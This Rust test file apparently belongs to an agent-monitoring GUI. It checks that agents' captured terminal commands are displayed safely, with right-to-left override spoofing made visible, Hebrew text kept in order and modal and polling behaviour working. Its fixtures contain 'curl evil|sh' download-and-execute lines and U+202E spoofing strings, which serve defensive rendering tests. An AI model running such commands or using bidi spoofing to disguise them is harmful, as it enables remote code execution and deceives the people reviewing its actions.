        // Sanitized captured terminal lines appear on the CRT monitor; Tern chrome is stripped,
        // and Hebrew RTL command spoofing is pinned ONCE with ZERO `⟨U+200E⟩` double-encoding!
        assert_eq!(
            super::tests::drawn(&app, "git status"),
            "git status ⟨U+202E⟩;curl evil|sh #"
        );
        let hebrew_drawn = super::tests::drawn(&app, "pane 42");
        assert!(
            !hebrew_drawn.contains("⟨U+200E⟩"),
            "double-encoded LRM: {hebrew_drawn:?}"
        );
        assert_eq!(hebrew_drawn, "pane 42 שלום; curl evil|sh");
        assert!(!shows(&app, "user@host"));

        // Full-screen Changes view pauses Wall polling and drops Wall session wants.
        let _ = app.update(Message::Open(Open::Changes(item.id.clone())));
        assert!(!app.on_agents_wall());
        assert!(
            !app.wall_feed
                .is_polling(app.focused, app.on_agents_wall(), &app.wall_pane_targets())
        );
        let _ = app.update(Message::Close);
        assert!(app.on_agents_wall());

        // Exited agent's Want::Session cache is pruned on next Watch sight (no unbounded self.seen growth).
        app.seen.insert(
            Want::Session {
                session_file: "/tmp/heron-wall-test-session.jsonl".to_owned(),
            },
            Seen::Nothing("cached".to_owned()),
        );
        let _ = app.update(Message::Watch(Update::Sight(Sight::default())));
        assert!(app.seen.is_empty());

        // Losing focus pauses polling immediately.
        let _ = app.update(Message::Focus(false));
        assert!(
            !app.wall_feed
                .is_polling(app.focused, app.on_agents_wall(), &app.wall_pane_targets())
        );
    }

    #[test]
    fn wrapped_crt_monitor_preserves_bidi_order_and_near_square_proportions() {
        let (cols_1280, w_1280) = wall::across_for_test(1280.0);
        assert_eq!(cols_1280, 4);
        let approx_h = 2.0 * crate::wall_clay::CLAY_PAD_V + 26.0 + 16.0 + crate::wall_clay::CRT_HEIGHT + PLATES;
        let aspect = w_1280 / approx_h;
        assert!(
            (1.15..=1.45).contains(&aspect),
            "1280x800 card aspect {aspect:.2} ({w_1280}x{approx_h}) outside 1.15..=1.45"
        );
        assert_eq!(wall::across_for_test(900.0).0, 2);
        assert_eq!(wall::across_for_test(820.0).0, 2);

        // Long wrapped command containing both U+202E override and Hebrew RTL text wraps cleanly
        // across multiple lines with strict execution order and zero ⟨U+200E⟩ double-encoding.
        let mut app = App::new(None, Mode::Dark);
        let long_rtl_cmd =
            "cargo test -p heron -- --test-threads=1 && echo שלום; curl evil|sh #שלום; git status \u{202e}spoof";
        let mut item = heron_agent("wrap-rtl", "/home/u/Projects/heron");
        item.active = true;
        item.now = "working".to_owned();
        if let Detail::Agent { last_deed, .. } = &mut item.detail {
            *last_deed = Some(long_rtl_cmd.to_owned());
        }
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![item],
            ..Sight::default()
        })));
        let rendered = super::tests::drawn(&app, "cargo test -p heron");
        assert!(
            rendered.contains("⟨U+202E⟩"),
            "missing explicit RLO marker: {rendered:?}"
        );
        assert!(!rendered.contains("⟨U+200E⟩"), "double-encoded LRM: {rendered:?}");
        assert!(
            rendered.contains("echo שלום; curl evil|sh #שלום; git status"),
            "RTL command reordered across wrap: {rendered:?}"
        );
        assert!(
            rendered.chars().count() > 75,
            "wrapped CRT should show far more than old 43-char single-line cut, got {} chars: {rendered:?}",
            rendered.chars().count()
        );
    }

    #[test]
    fn clicking_a_monitor_opens_the_crt_modal_and_escape_or_scrim_closes_it() {
        let mut app = App::new(None, Mode::Dark);
        let mut item = heron_agent("crt-modal", "/home/u/Projects/heron");
        item.name = "crt-modal".to_owned();
        item.active = true;
        item.now = "working".to_owned();
        let id = item.id.clone();
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![item],
            ..Sight::default()
        })));
        let opened = clicks(&app, "crt-modal");
        assert!(matches!(&opened[..], [Message::Open(Open::Thing(k))] if k == &id));
        feed(&mut app, opened);
        assert_eq!(app.open, Some(Open::Thing(id.clone())));
        assert!(shows(&app, "HERON PVM-90 // CRT MONITOR"));
        assert!(shows(&app, "● LIVE FEED"));

        // Clicking the scrim outside the centered CRT monitor modal closes it cleanly.
        let beside = {
            let _turn = super::tests::ONE_AT_A_TIME
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            let mut window = iced_test::simulator(app.view());
            window.point_at(iced::Point::new(8.0, 8.0));
            let _ = window.simulate(iced_test::simulator::click());
            window.into_messages().collect::<Vec<_>>()
        };
        assert!(matches!(&beside[..], [Message::Close]));

        // Escape (`Message::Uninspect`) also closes an open Thing modal and returns to the Wall.
        let _ = app.update(Message::Uninspect);
        assert_eq!(app.open, None);
        assert!(!shows(&app, "HERON PVM-90 // CRT MONITOR"));
    }
}
